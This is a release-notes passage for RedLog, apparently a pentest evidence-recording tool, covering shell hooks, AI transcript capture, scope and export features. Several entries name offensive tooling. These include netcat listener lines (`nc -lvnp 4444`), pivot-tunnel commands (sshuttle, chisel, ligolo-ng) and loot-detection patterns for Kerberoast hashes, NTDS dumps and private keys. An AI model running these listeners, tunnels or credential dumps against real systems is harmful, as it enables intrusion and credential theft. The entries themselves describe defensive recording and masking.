  hook.** `PROMPT_COMMAND="$PROMPT_COMMAND; history -a"` placed after the
  hook's `source` line used to record `history -a` at every prompt and drop
  every typed line. A piece put in front (`PROMPT_COMMAND="x;$PROMPT_COMMAND"`)
  used to record every line with that piece's exit status. The hook now puts
  its own pieces back at both ends at the next prompt; the operator's pieces
  still run and still see the line's `$?`. (#36)
- **bash prompts start fewer processes.** The bash hook read the shell's
  history through `$(history 1)` two or three times per command. Each read
  was a fork, and on macOS's bash 3.2 that was most of what even a stopped
  terminal paid per command. It now reads history through a private
  per-shell file in `~/.redlog`, emptied after each read. (#25)
- **The PowerShell prompt no longer waits for RedLog.** The PowerShell hook
  now writes each command's two events to `~/.redlog/outbox/` and a sender
  inside the same shell delivers them. Before, the prompt sent both itself,
  each with a 2 s timeout. When RedLog is not running, events are kept for
  replay as before. When a shell closes before its events are sent, they are
  kept for replay too. The "not being recorded" notice can appear one prompt
  later than before. `REDLOG_SENDER=off` restores the old way. Verified with
  pwsh 7.7 on macOS; Windows PowerShell 5.1 and Windows itself are not yet
  verified. (#25)
- **Switch between AI sessions and filter their tool calls (#15).** In
  Activity > AI conversations, each session opened from the session menu
  gets a tab beside "All sessions" (up to four), reached with the arrow keys.
  Switching back finds the session scrolled and folded as it was left. Two
  filters narrow the loaded tool calls: by target, read from the call's own
  input with the same code as the scope warning and from the captured rows
  that name it, and "Verified only". A verified call now lists one line per
  command run instead of one per captured row. Live updates are gathered for
  300 ms, and a long session draws 200 entries at a time.
- **The export dialog previews and approves AI transcripts (#14, Spec 080).**
  A bundle of the whole project shows an "AI transcripts" section, closed by
  default. It lists each session with its status, line and byte counts and
  what masking replaced, shows the masked text, and asks for approval of the
  sessions you tick; nothing is ticked by default. The app then asks in its
  own dialog, which names each session and defaults to Cancel. A refusal says
  why: the export leaves events out, a transcript is not text, or it changed
  after the preview. Both verifiers now also fail an approval row or a v5
  manifest that writes a key twice.
- **Opening a project no longer rereads every AI transcript.** RedLog
  reread the whole saved copy of each Claude Code and Codex transcript, and
  sometimes the transcript itself, each time a project opened. Now it reads
  only what is new. A transcript file replaced at the same path is now read
  from its start. Before, the read went on from the old position, and new
  turns were lost.
- **The shell prompt waits less for RedLog.** In zsh and bash on macOS and
  Linux, the hook now writes each event to a file in `~/.redlog/outbox/`
  (owner-only, removed once delivered), and a background helper, one per
  terminal, sends it to RedLog. The prompt no longer starts `curl` for each
  event or `python3` to finish a captured command. Events reach RedLog in
  order. When RedLog is not running, events are kept for replay as before,
  and the scope and unsaved notices still appear. A scope notice for a
  command that finishes before RedLog answers appears at the next prompt.
  `REDLOG_SENDER=off` restores the old way. Git Bash and PowerShell are
  unchanged. (#25)
- **Web pages can no longer reach RedLog's local API.** The API on
  127.0.0.1 refuses any request a browser marks as coming from a page,
  including pages on other local ports, and answers no CORS preflight. Shell
  hooks, the CLI, the relay and plugins are unaffected.
- **A capture source that stops says so, and every export carries it (#4).**
  The file watcher now records `capture_source_down` when chokidar fails or is
  missing, retries from 2 s up to 60 s, and records `capture_source_up` when it
  is watching again or is switched off. Before, an error after start was
  ignored and the watcher stayed dead in silence. The pair shows as a
  `source-down` interval. A gap row of the new content-free shape
  (`gap_contract: 1`, closed keys, codes and counts only) is exported whatever
  the scope or a do-not-export mark says, and both verifiers fail a bundle
  whose row claims that shape and carries anything else. Existing gap rows are
  judged as before. The export preview counts a source that went down.
- **The AI transcript says who ran each command and whether RedLog captured
  it (#15).** Each execution row carries one of three labels, an icon and a
  word: Operator (a captured command no AI tool call claims), Verified (an AI
  tool call that a captured row names by its `agent_cause`, and that row
  itself) and Reported only (an AI tool call nothing captured names). A
  verified call lists the captured rows under it, each with "Show on the
  Timeline"; a captured row says which tool call ran it. The link is the
  recorded identifiers only, never the time or the command text.
- **RedLog's capture browser stops asking Google about forms.** Chrome sent
  an autofill lookup (`content-autofill.googleapis.com`) for each form a page
  showed, recorded as out-of-scope traffic. RedLog's own profile now turns
  that lookup off; local autofill still works. (#38)
- **Claude Code commands can name the tool call that ran them.** Settings >
  AI integrations > Claude Code has a new option, off by default, that adds
  hooks to Claude Code's settings. With it on, a command that RedLog records
  from a Claude Code Bash tool call (`redlog-run`, a PTY-wrapped tool,
  `redlog-send.sh`) carries that call's `tool_use_id` as `agent_cause`. The
  hooks never block Claude Code, change its input or add to its context. Two
  Bash calls started at the same moment are not linked. macOS and Linux only.
  (#15)
- **A bundle can carry the AI transcripts the operator previewed and approved
  (#14, Spec 080).** By default no export includes the raw AI transcripts. A
  bundle of the whole project can now carry chosen sessions, masked by the
  bundle's policy and cut at the export's snapshot, after the operator approves
  exactly those bytes for that one export. The approval is a signed
  `system.raw_transcripts_approved` row on the chain and is repeated in
  `manifest.rawAgentTranscripts`; the app's verifier and `tools/redlog-verify.py`
  fail a bundle whose transcripts no matching approval covers, or whose bytes
  differ from it. While the export withholds any event, no transcript can be
  approved. The approval takes a press in a native dialog of the main window
  that names each session and its counts; Cancel is the default. Both verifiers
  also refuse a symbolic link anywhere in a bundle. Older bundles verify as
  before. The export dialog's preview arrives in a follow-up.
- **Opening a large project no longer freezes the window during the database
  check (Spec 073 FR-039a).** The `quick_check` that runs on every open now runs
  in a worker. The picker shows the database size and the seconds elapsed, and
  offers Cancel while the check only reads; Cancel leaves the project closed
  and unchanged. A rebuild of damaged indexes cannot be cancelled, and the
  picker says so. Nothing of the project starts until the check passes. On a
  1.8 GB database the window answered every 100 ms ping during the check
  (before: one ping, blocked 13 to 19 seconds).
- **Burp Suite or Caido in front of RedLog, with a check.** Settings ▸ Browser
  & HTTP capture shows the upstream proxy settings for Burp Suite and Caido
  that send their traffic, Repeater requests included, on to RedLog's
  listener, and a **Check the chain** button that sends one verification
  request through the Burp or Caido listener and passes only when RedLog
  reports it. (#176)
- **Burp and Caido scopes are previewed, and only exact rules come across.**
  The create-project card and the Targets page read a Burp project options
  file or a Caido scope, list what would be added, what would be excluded and
  every rule left out with its reason, and write nothing until the import is
  confirmed. A rule limited to a protocol, port or path, a regex that is not a
  single host, a Burp simple-mode URL prefix, and a subdomains-only rule without
  its bare domain are no longer widened to a host rule. The import merges into
  the current scope and saves the same way an edit does. (#176)

  **Behaviour change for an existing project:** a `scope.scopeFile` that
  points at a Burp file now takes only the exact rules too. Before, it took
  approximations (a host whose rule was limited to a protocol, port or path,
  or a regex read as a host), so the scope in force can be narrower than it
  was. Settings ▸ Scope lists each rule of the file that is not in force, with
  the reason, and the file's exclusion rules, which a scope file never applied.
- **A damaged project database is checked for on every open, and can be
  recovered into a copy (Spec 073 FR-039a).** Each open runs SQLite's
  `quick_check` before anything reads or writes the database. When every problem
  is inside an index, the index is rebuilt in place (`REINDEX`, recorded in
  `integrity-log.jsonl`) and the project opens. Otherwise it is not opened and
  nothing in it is changed. "Recover into a copy…" in a project's menu copies
  every row that can still be read into a new folder, with
  `recovery-report.json`: rows kept and the rowids that could not be read,
  every break in the chain of what was kept, and the signing-key changes kept.
  The copy is a backup folder, so "Restore from backup" opens it as a project.
  On a 1.8 GB database the check adds about 4.6 seconds to an open.
- **A project restored on another computer keeps signing (Spec 073 FR-039).**
  An operator's signing key can now change over one chain while the operator id
  stays the same. A change is a chained `system:signing_key_added` row signed by
  the new key, and endorsed by the previous key when that key is on the same
  computer. The Evidence page, the app's bundle check and `tools/redlog-verify.py`
  follow those rows from the operator's first key; the key periods the database
  and `operators.json` (`signerKeys`) list must equal them, or the check fails.
  A change the previous key did not endorse is named with its time and the new
  key's fingerprint, and a bundle with one exits 6 (`keyChangeUnendorsed`)
  unless `--hash-only` is given. A restore on a computer without the operator's
  key (or with a different one, or back on a computer it was on before) no
  longer refuses: it shows the new key's fingerprint, and the project writes the
  change as its first row when it is next opened.
  Bundles from before verify as they did.
- **A closed project can be backed up and restored (Spec 073 FR-038, FR-039).**
  The project menu in the picker has "Back up…": RedLog writes a folder with a
  consistent copy of `timeline.db` (rows still in the WAL included), every other
  project file, and `redlog-backup.json` with each file's size and SHA-256.
  Signing keys and the API token are not in it; the old rows verify with the
  public keys the database holds. "Restore from backup" checks the manifest,
  every hash, the engagement and the free space before it
  writes, then restores to a new project folder. It never overwrites a project
  and refuses an engagement that is already on this computer.
- **Archive a closed project.** The project list can archive and unarchive a
  project that is not open. An archived project opens read-only: nothing is
  captured, no row or setting is written, no cleanup runs, waiting handoff
  files stay for later, and its database and WAL keep their bytes. The status
  bar says "Read-only". Unarchive makes the next open an ordinary one.
  (Spec 073 FR-031, FR-032)
- **Pivot setups are read by the same tunnel reader the Timeline uses.** An
  out-of-scope `ssh -D`, `sshuttle -r`, `chisel client` or ligolo-ng
  `-connect` is still asked about rather than withheld. That decision now
  comes from the tunnel reader, in the row's recorded shell (POSIX or
  PowerShell). A line the reader refuses (a variable, an option it does not
  know, a PowerShell `&`) is no longer taken for a setup. A setup in a later
  command on the line, or in the `-o DynamicForward` form, is. The tunnel
  reader also reads `ligolo` and `ligolo-ng` as the ligolo-ng agent, so they
  appear on the Timeline and in the HUD. The old regular-expression pivot
  detector is deleted. (Spec 077 T061)
- **A shell in a container can record its commands.** While a project is
  open, RedLog keeps a copy of its identity in `~/.redlog/container/`, a
  directory that holds nothing else. A container that mounts it read-only,
  with `~/.redlog/pending` mounted over its `pending`, keeps each command in
  the spool, and RedLog writes it to the project within 30 seconds. The
  container gets no token, and its output is not recorded.
  `docs/container-capture.md` has the commands for Docker and Exegol. (#176)
- **The hook spool reads regular files only.** A symbolic link, FIFO, device
  or directory in `~/.redlog/pending` is no longer opened. It is moved, as it
  is, into `pending/quarantine/_unknown/` and counted as malformed. Before, a
  link was followed to the file it named, and the parse error quoted the first
  ten characters of that file in the quarantine note. A FIFO stopped the app
  until something wrote to it. This matters once something other than this
  machine's shells writes into the spool, such as a container. (#176)
- **Deliver by the scope at the time of each event.** `POST /api/export/bundle`
  (`{ "scope_basis": "at-event" }`), `GET /api/export/har?scope_basis=at-event`
  and `redlog-cli export bundle --scope-basis at-event` judge each row by the
  scope that was in force when it happened. A row that was out of scope then is
  withheld as out of scope. A row whose scope then cannot be told, including
  one recorded before the project's first scope version, is asked about. Every
  delivery record now says which basis it used (`basis.scopeBasis`); the
  default and the app's Export menu stay `current`. (Spec 077 T103)
- **The reader says when a row's scope at the time differs from now.** RedLog
  replays the scope versions on the chain to work out whether each row was in
  scope when it happened. When that differs from the scope now, the reader's
  first line adds "Out of scope at the time" or "Scope at the time unknown".
  Rows recorded before a project's first scope version get no word; they still
  count as unknown at the time. (Spec 077 T102)
- **A delivery names the scope version it was judged by.** The delivery record's
  `basis.scopeVersion` is now `{ id, scopeHash }`: the `system.config_changed`
  row whose scope was in force, and that scope's hash. An export plan, `GET
  /api/export/har` and `POST /api/export/bundle` fail with `scope-not-on-chain`
  rather than make a file from a scope the chain does not hold. API reads only
  look the version up and give `null` when the scope on disk has moved since
  the last version. Bundles and files made before this keep `scopeVersion:
  null` and verify as before. (Spec 077 T103, first part)
- **The chain records which scope was in force.** Each time the effective scope
  changes, a `system.config_changed` row carries it whole as
  `scope.effective`: on the save that changed it, or, when the scope on disk is
  not the last one on the chain at a project open, a save or an export plan, on
  a row of its own marked `observed`. The first open of an existing project
  writes one such row. (Spec 077 T101)
- **An attached Nmap, ffuf or nuclei file shows its rows.** When the file
  attached with `redlog attach` or the Evidence page is Nmap XML, ffuf JSON
  or nuclei JSONL/JSON, its inspector lists the tool's own fields. Nmap rows
  show host, port, protocol, state, service and version. ffuf rows show URL,
  status, length and words. nuclei rows show template, matched-at and the
  template's own severity. RedLog adds no rating. A command whose recorded
  line names the file with `-oX`/`-oA`, `-o`, `-je` or `-jle` is shown and is
  one click away. The first 500 rows are shown, and the rest are counted. The
  inspector also says when the file was larger than what was read, when it
  ends inside a record, or when some records could not be read. The saved
  copy and its row are unchanged. (#176)
- **A subagent sits under the tool call that started it.** In the AI reading, a
  Claude Code subagent's turns are indented under the Agent call that started
  it, when the rows record that call. When they do not, the subagent stays in
  the session its rows name, as before. Nothing is matched by text. (#15)
- **A Claude Code subagent's rows name where it came from.** Rows read from a
  `subagents/agent-<id>.jsonl` file now record the agent id, the session that
  started it, and, when Claude Code has written it, the tool call that started
  it. The tool result of that call records the agent id too. Rows captured
  before this, and rows of transcripts without subagents, are stored as before.
  (#15)
- **Loot detection finds AD and SSH credentials.** Captured output is now
  checked for NetNTLMv2 responses (Responder, ntlmrelayx), Kerberoast
  (`$krb5tgs$`) and AS-REP (`$krb5asrep$`) hashes, SAM and NTDS account lines
  (`user:rid:LM:NT:::` from secretsdump or nxc), whole OpenSSH private keys and
  PuTTY `.ppk` keys. Each one is a loot row linked to the command that printed
  it, and an export masks it as it masks other loot. Two OpenSSH keys of one
  type are now two values; before, only the header and first line were kept,
  and those are the same for every such key. (#176)
- **The AI conversation reads as turns, by session.** Each user prompt and what
  followed it, thinking, tool calls with their output and the reply, fold
  together as one turn. A switch shows the conversation without thinking (the
  default), commands and their output only, or the full transcript, and each
  project remembers the choice. With more than one session, each session has a
  heading. A subagent's turns are grouped under the label Subagent, inside the
  session its rows name. The rows do not record which tool call started a
  subagent, so a subagent is not placed under a tool call. (#15)
- **A terminal in tmux is named by its pane.** The bash, zsh and PowerShell
  hooks record the tmux pane a shell runs in (`tmux_pane`, such as `%3`, and
  `tmux_target`, such as `op:2.1`) with every event. The Timeline names that
  terminal `zsh tmux op:2.1` instead of `zsh 4821`, and the event detail lists
  the pane. The hooks ask tmux once when the shell starts and not for each
  command. A shell outside tmux, and every row recorded before, reads as it
  did. (#176)
- **A PowerShell terminal no longer stops sending after one dropped request.**
  A RedLog that took the connection and reset it is now seen as running, even
  when the first request of a busy shell took over a second. Before, that
  request was taken for a stale port and the next 30 s of rows went straight
  to the spool. (#196)
- **The AI conversation says who said what.** Each turn in the AI reading is
  labelled as the user prompt, the assistant reply or thinking, next to the
  agent's name. Thinking stays folded and shows its length until it is opened.
  A tool call reads as `$ <command>` for a shell tool and `<Tool> <path>` for a
  file tool. Its other input fields are listed by name below it, and text keeps
  its line breaks. A copied step keeps every field. Linking a tool call to the
  shell command it ran is still open. (#15)
- **First run says when WSL commands arrive late (#101).** On Windows with WSL
  in NAT or unset networking, "Record my WSL …" now shows the same reminder as
  the WSL distro list in Settings: commands arrive within a minute, a terminal
  outside RedLog loses their output, and the `.wslconfig` fix. Mirrored
  networking, or a failed read, shows nothing.
- **The capture browser launch says when nothing is recorded (#109).** RedLog
  now waits for the browser's first answer on its debugging pipe, for up to
  10 s. No answer: the browser stays open, a warning says RedLog is not
  recording it, and `browser_launched` says `cdpTransport: 'none'` with
  `cdpReason: 'no_answer'`. Chrome 158 and Edge 160 on Windows 11 gave no
  answer on their default profiles. A browser that hands the launch to one already open is
  reported as a failed launch and gets no `browser_launched`. An answered launch
  records the browser's product as `cdpProduct`. (#151)
- **The HUD costs less while the address is exposed (#37).** The recording
  bar, the exposed bar and the alarm frame now blink on one clock, so an
  exposed HUD draws no more frames than a recording one. On Windows 11 the
  GPU process went from 1.3–2.5% of a core to 0.6% while exposed, and the
  HUD's own process from 1.0–1.8% to 0.4–0.5%. The alarm's cycle is 1.1 s,
  where it was 0.9 s.
  The alarm's red tint, its border and the corner marks are now drawn once
  and shown or hidden, where each step used to redraw the whole panel. An
  exposed HUD still costs about a tenth more than a recording one. While the
  alarm flashes, the HUD's text is drawn with the same greyscale smoothing as
  on a safe HUD, where it used to switch to ClearType.
- **Filtering the Timeline no longer holds up recording (#23).** With text in
  the Timeline's filter box while events arrived, RedLog stopped responding
  for seconds at a time and events sent by shell hooks timed out. Measured on
  Windows 11 with 210,000 events and 50 arriving a second, the longest stall
  went from 6.7 s to 0.5 s, and events refused in 30 seconds from 533 of
  1,604 to none. While history is still loading, the count of earlier
  matches stays pending instead of being asked again for every page.
- **Screen Recording, said before the first screenshot (#175).** On macOS the
  first-run page reads the permission without asking for it. When it is
  denied, a notice says a screenshot would hold only the wallpaper, opens the
  Screen Recording pane, and says macOS may ask to quit and reopen RedLog. It
  blocks nothing, and coming back to the window re-checks.
- **Verify and export count instead of spinning.** While the chain walk runs,
  the Evidence line says "1,000 of 2,500 events walked" and updates every
  thousand rows. While an export runs, its button says how many events it is
  writing.
- **⌘⇧M gives focus back.** Inside RedLog, the marker line takes focus to its
  title. When it closes, by saving or with Esc, focus returns to the field
  it was opened from, such as the terminal, so the next keystroke lands
  where you were typing.
- **Copy answers in place.** After a copy, the button shows a check and
  "Copied" in the safe colour for 1.5 seconds and announces it to screen
  readers. It keeps its width, so nothing beside it moves.
- **Dropping files says where they go.** The overlay over the window now names
  the project ("Drop to add to the evidence chain of Acme-Q3"), the number of
  files when the drag says it, and that RedLog computes each file's SHA-256
  and asks you to confirm before anything is copied.
- **`?` lists the keys on every page.** It used to work only on the Timeline.
  The panel shows the page's own keys first (the Timeline's, or the
  Terminal's tabs and font size), then the keys that work everywhere, all
  from the table the handlers use. In a text field or the terminal, `?` is
  still just a character. The panel closes from a labelled icon button.
- **Settings lists what RedLog changed on this machine, and undoes it.**
  Settings ▸ Commands & terminal ▸ Changes on this machine names each shell
  profile or settings file that carries a RedLog hook line. Restore takes the
  lines out after a confirm and leaves your own lines in place. RedLog's
  mitmproxy CA needs administrator rights to untrust, so the page shows its
  fingerprint and the command instead of a button. The first-run screen says
  where this page is. (#175)
- **A new project can start from the scope you already have.** The import
  button on the create dialog now also reads a Burp Suite scope (advanced or
  simple mode) or a Caido scope preset. RedLog scope is by host, so the dialog
  says how many rules also limited a protocol, port or path, and names any
  rule whose host it cannot match instead of guessing. From the second
  project on, the dialog offers the exclusions and personal domains of the
  project opened last, off until ticked; targets are never copied. A Burp
  file used as a project's scope file now yields matchable entries. Before,
  its regexes came through as text that matched nothing. (#175)
- **Storage used, by store, and a cleanup of large files.** Settings, under
  data rules and retention, shows how much the project's database, HTTP
  bodies, terminal recordings and screenshots take. It offers to remove the
  files of 10 MB or more that no in-scope event uses, after an acknowledged
  confirmation. Every event stays on the timeline with its hash, so the hash
  chain does not change; a recording whose session has not ended and anything
  written in the last minute are left alone. With no scope set, the
  confirmation says that evidence files count too.
- **The terminal check works in a tab that was already open.** For zsh, the
  line to paste now loads the RedLog hook and puts the check on the next
  prompt, so a tab opened before the install needs one more Enter instead of
  a 60-second wait. For bash, the timeout offers the one line to run in that
  tab. Once connected, RedLog says that `redlog status` and `redlog attach`
  work in that terminal. (#175)
- **Plain words for the two kinds of event.** The interface no longer says
  "chained", "logged tier", "cast" or "unattributed": events are in or outside
  the hash chain, a terminal session has a terminal recording, and an
  attachment is "not linked to a target". The filter chip is "Hash chain
  only". The tier badge and its tooltip are translated for the first time.
- **Paste an image to keep it as a screenshot.** ⌘V (Ctrl+V) on the
  Screenshots or Evidence page stores the image on the clipboard in the
  project's screenshots folder, with its SHA-256, as a screenshot event marked
  "pasted", so it is in the chain like any capture. A paste into a text field
  is still the field's; no image, an empty one or one over 50 MB stores
  nothing and says why. Checked on macOS; Windows and Linux are #163.
- **⌘K keeps the selection where the keys put it.** Scrolling the list under a
  resting pointer no longer moves the highlight back under the mouse, and a
  click no longer takes focus out of the search field. A hairline now
  separates the kinds of result, a row along the bottom names the keys, and
  the search warnings use the danger and warning colours.
- **The dashboard says whether you are recording, not how the chain is
  doing.** The record overview shows the total, the three newest markers (one
  click opens it on the timeline) and the way into the activity page. The
  chained / local-only counts and the anchor state are on the Evidence page;
  the dashboard mentions them only when something is wrong. On a wide window
  the network card and the project summary sit side by side. (#136)
- **The title bar says which project is recording, and when it is not.** The
  project name is the strip's brightest text. A pause draws a thin warn line
  along the title bar's top edge, with "Paused" and Resume beside the name.
  When several out-of-scope targets arrive within two minutes, one quiet line
  asks "Recording into <project>. Switch project or pause?"; it acts only on
  your answer, and "Keep recording" quiets it for 30 minutes.
- **The title bar is the project, export and the capture browser.** The
  screenshot, add-file and marker buttons moved off it, so it stays one row at
  the 800px window floor. Each keeps its shortcut and a command palette entry
  (Add marker is new there), and screenshots and files keep a button on their
  own page.
- **The status bar says nothing about a scope that is fine.** With rules set
  and nothing out of scope, the scope chip is gone; it returns for an
  observation, a read that failed or a scope that is not set. Its state colours
  and the IP and recording states use the app's safe, warn and danger tokens.
- **The Settings home tags only the rows that cross their block.** "Current
  project" and "Enabled per project" are gone from rows already under Capture
  sources or Project settings; the command hook keeps "This machine" and data
  retention keeps "Project and machine".
- **The content reader can show only matching lines, line numbers and
  terminal colours.** Three toggles next to Find: "Matching lines only" keeps
  the lines that contain what you typed, numbered where they were; "Line
  numbers" numbers the section on screen; "Terminal colours" draws ANSI colour
  and bold and hides the escape codes. All three apply to the section that is
  loaded, change nothing that is stored, and copy and save still give the
  recorded bytes. Marking a selection needs them off.
- **Undo instead of a dialog for changes that can be taken back.** Deleting a
  screenshot file, removing a delivery rule and resetting the layout no longer
  ask first. The change shows at once, with Undo for eight seconds; a file or
  a rule is removed only when that window closes. Changes that cannot be
  taken back keep their confirmation.
- **A still dot on Timeline when events arrive elsewhere.** It has no count and
  no pulse, and opening the timeline clears it.
- **Shortcuts beside the actions they do.** The empty Screenshots view draws
  the capture shortcut in its button, and the empty timeline shows the marker
  shortcut.
- **The title bar is the project, export and the capture browser.** The
  screenshot, add-file and marker buttons moved off it, so it stays one row at
  the 800px window floor. Each keeps its shortcut and a command palette entry
  (Add marker is new there), and screenshots and files keep a button on their
  own page.
- **The status bar says nothing about a scope that is fine.** With rules set
  and nothing out of scope, the scope chip is gone; it returns for an
  observation, a read that failed or a scope that is not set. Its state colours
  and the IP and recording states use the app's safe, warn and danger tokens.
- **A hidden or minimised RedLog window stops its display timers.** Counters
  that redraw every second and status reads that feed a card ran whether or
  not anyone could see the window, and RedLog spends most of an engagement
  behind the operator's own tools. Eight of them now stop while the window is
  hidden and run once, at once, when it comes back: the elapsed time of an
  install and of a pause, the AI session list, the anchor list on the
  dashboard and the Evidence page, free disk space, the HTTP proxy's state on
  the first-run card, that screen's "nothing has arrived" check, and the
  search index's catch-up. Capture runs in the main process and is not
  affected. The 30-second capture health read is left running. (#153)
- **One filter chip, one tab row and one search field across the app.** The
  HTTP history's method and status buttons now have an edge before they are
  chosen and say whether they are pressed; its toolbar is two rows, the page
  heading and a filter strip, instead of one that wrapped. Loot, screenshots
  and the filter bar draw the same chip, Evidence, Targets & Scope and the
  activity page the same tabs, and their searches the same field. Status
  colours are the app's own warn, safe and danger tokens, error text is danger
  red rather than the brand red, and the terminal and session replay draw on
  the app background in JetBrains Mono at 13px. Settings group headings and
  page titles follow the standard's sizes. (#154)
- **An HTTP request can be copied as raw HTTP.** Beside "Copy as curl", the
  HTTP detail has "Copy raw request": the request line, the headers in the
  order recorded, a blank line and the body, with CRLF line ends, which is
  what `sqlmap -r`, `ffuf -request` and a proxy's repeater read. An HTTP/2
  capture is written as HTTP/1.1 with its `:authority` as `Host`, and
  `Content-Length` is the length of the body given. A request whose headers
  or body the capture cut short, a binary body and one over 1 MiB are refused
  with the curl copy's reason, not copied in part. (#131)
- **First run starts on the capture browser, and names its other ways in.**
  The HTTP(S) step now defaults to the capture browser RedLog launches, which
  trusts the CA by its key and changes nothing on the machine; your own browser
  is the second choice. An AI agent link sits on the first screen. When only
  mitmproxy is missing, the way past it says "Record commands, set up HTTP
  later". With the built-in terminal open, both verification states stay at
  the top of the page. The external terminal path says what ssh and tmux
  sessions record. (#135)
- **The Timeline of a large project shows its first rows in about a second.**
  Each page the Timeline shows asks which of its rows are held back from
  delivery, and the app answers on its main process. Two of the reads behind
  that answer did not use the index built for them and went through every HTTP
  row and every shell row of the project: 1.2 s a page at 198,000 rows, with
  every other request waiting behind it. They take about 10 ms now. On the
  Windows laptop of #19, in the app, the first rows came 11 s after the click
  and come 1.2 s after it now; a page of rows comes back in 10–16 ms where it
  took 0.8 s. Scrolling is not smoother for it: with rows arriving on time the
  95th-percentile frame is 106–119 ms, as it was in November. (#19)
- **An Evidence Bundle of a large project is previewed and written in about a
  quarter of the time.** The bundle's file list and its counts are collected in
  the read that selects the Events, where each used to read the selection
  again: a whole-project bundle now reads the project as often as an NDJSON
  export does, in the preview and in the check before writing. On a
  198,000-row project on the Windows laptop of #19, in the app, the preview
  went from 63 s to 17 s and writing from 128 s to 31 s, one run each, and the
  main process's peak memory from 2.3 GB to 0.9 GB. What is exported is
  unchanged. That project has no screenshots, recordings or bodies on disk, so
  copying files is not in those figures. (#19)
- **A listener started behind `nohup` or `graftcp` is left alone, like one
  started bare.** `nohup nc -lvnp 4444` and `graftcp nc 10.0.0.1 4444` were
  read as `nohup` and `graftcp`, and so went through a relay, which costs `nc`
  its Ctrl-Z / `stty raw -echo` / `fg` upgrade. Both are read through now.
  `watch` and `fzf` draw the whole screen and are left alone as well, as `top`
  is. An operator's own
  `~/.redlog/command-class.json` still has the last word. (#134)
- **Picking a host or an operator in the command palette filters the Timeline
  on the first visit too.** The pick is held until a Timeline has applied it.
  It used to be an event sent a tick after the page move, which a Timeline not
  mounted yet could miss (#153).
  - The causal graph's layout library loads when a graph is first opened, not
    with the first screen: the entry script is about 80 KB smaller.
  - "Copy full" on a long stream is a button of its own beside the fold
    toggle, where it was a control inside that toggle.

- **Settings has ten pages, and a thing is done on the page that shows it.**
  The HUD settings are a section of Settings ▸ Appearance & interface. Loot
  detection sits with the delivery rules and the disk budgets on Settings ▸
  Data rules and retention; its row on the settings home says how many rules
  are on and how many days are kept.
  - An AI tool's integration is installed, updated, restored and removed on
    the tool's own row in Settings ▸ AI agent capture. Removal asks the same
    question it asks on Plugins, and none of these turns recording on for the
    project. An integration waiting for its permissions to be reviewed is
    still reviewed on Plugins.
  - The port of a Chrome you start yourself is under "Advanced browser
    routing" on Settings ▸ Browser & HTTP capture. The section is closed until
    opened; it opens by itself when the project uses a port other than the
    default, when a connection check has answered, and when a settings search
    lands on one of its fields.
  - Screenshot quality comes before the external capture tools on Settings ▸
    Other capture sources.
- **One switch for each optional capture source.** The file watcher, the
  process monitor and the connection monitor are three rows on Settings ▸ Other
  capture sources, each with its own switch. The "Host monitors" group switch
  above them is gone. The PowerShell transcript switch is on Settings ▸
  Commands & terminal, on Windows. These sources are not integrations any
  more: Plugins has no row for them, disabled or not.
  - A project keeps recording what it recorded. Its old `packs` /
    `packMembers` keys are read once and saved as `optionalCapture.<source>`:
    a source stays on if its group was on, its own switch was not off, and the
    group's integration was not disabled on this computer. Nothing that was
    off is turned on.
  - A project file saved by this version no longer has the old keys. An older
    RedLog opening it finds all four sources off.
- **RedLog looks for an update by itself again.** At every launch, and each
  time the project picker comes up, it asks GitHub for the latest release. When
  there is a newer one a dialog says so, as it does after "Check for updates"
  in About. Since 2026-11-18 the check ran only from that button, which the
  project picker has no way to reach.
  - It is one request to `api.github.com` per launch and per return to the
    picker. There is no switch for it.
  - Offline mode is a setting of a project, so the check follows the project
    opened last in this run. A launch that lands on the picker has opened
    none, and the request is sent.
  - A version you have answered about is not asked about again until RedLog
    restarts. The button in About asks again.
  - A development build does not check by itself.
- **A machine that runs a candidate is offered the next candidate.** On a
  version with a suffix (`0.20.0-rc.2`) the update check looks at every
  published release and offers the newest, candidate or full: rc.3 while that
  is the newest, then 0.20.0. A machine on a full release is not affected: it
  reads the latest full release and is never offered a candidate.
  - This starts with the candidate that carries the change. rc.1 and rc.2 read
    only the latest full release, so they are not told about a later
    candidate; install the next one by hand.
  - On Windows the candidate downloads inside RedLog like any update. If the
    updater cannot read it, the release page is offered instead.
- **`redlog attach <file>...` adds a file to the project from the terminal
  (D36).** In bash, zsh and PowerShell, with the hook loaded. The file is
  copied into the project, hashed and recorded as the Evidence page's "Add
  file" records it, up to 200 MiB. One line per file says its name, the start
  of its SHA-256 and its size.
  - It attaches at once: the app shows no confirmation, because typing the
    command is the pick. The row says it came from a terminal, and from which
    one; its title in the activity list ends "(attached from a terminal)".
  - An empty file is refused. With no project open, or the app not reachable,
    the command says so and attaches nothing; it does not queue the file for
    later.
  - It works while recording is paused and in a terminal set not to record.
  - The local API has a new route for it, `POST /api/artifact`. Any program
    that holds the API token can call it and have the app copy a file this
    user can read into the project. The row's source is how such a file is
    told apart from one picked in the app.
- **A pager runs on your terminal again (D32).** While a command was recorded,
  RedLog set `PAGER`, `GIT_PAGER`, `MANPAGER` and `SYSTEMD_PAGER` to `cat`:
  `git log` and `man` printed everything at once, and into the record. Your
  own pager now runs, on your terminal, and what it shows is not recorded. The
  command's row says "interactive program — output not relayed".
  - It is decided per run: `git log | cat` and `git --no-pager log` start no
    pager and are recorded whole. `core.pager` applies as before.
  - Where a pager could not run, the old behaviour stays: no controlling
    terminal, a pager you set to `cat`, a temporary directory whose path has a
    space or that is mounted `noexec`, Windows.
  - Not run before this release: `man`, `systemctl` and `journalctl`.
- **PowerShell: `redlog status`, and a line when a command is not saved.**
  `redlog status` asks the app and says whether this terminal is being
  recorded, as the bash and zsh hooks do; `$LASTEXITCODE` is 0 only while it
  is. When a command could not be delivered, the next prompt says why, once
  per reason: RedLog not reachable, or no project open.
- **Connecting a terminal shows what will change before it changes (D8).** The
  flow lists each file an install changes, the lines it adds, whether the
  file is new, and an earlier RedLog line it removes, and waits for Install.
  Opening the flow no longer installs anything.
- **The installed app ships the command-line client (D38).** `redlog-cli.js`
  is in the app's resources, and Settings > About shows the line to run it
  with, with the installed path. It runs with your own Node.js: the packaged
  binary cannot run it.
- **The export preview counts in-scope rows that are this machine's own
  addresses (D39).** A scope entry covers every port on its host, so with
  `127.0.0.1` in scope a forwarded port and an unrelated local service both
  leave with the export. The preview now says how many such rows there are,
  and the scope settings say that an entry covers every port.
- **The recording label in the status bar no longer overlaps the IP state.** At
  some window widths "Waiting for events…" was drawn over its neighbour. It
  is cut short at every width now.
- **Dependencies.** Electron 45.7.0, and minor and patch updates of ws,
  chokidar, js-yaml, lucide-react, @tanstack/react-virtual and the two fonts.
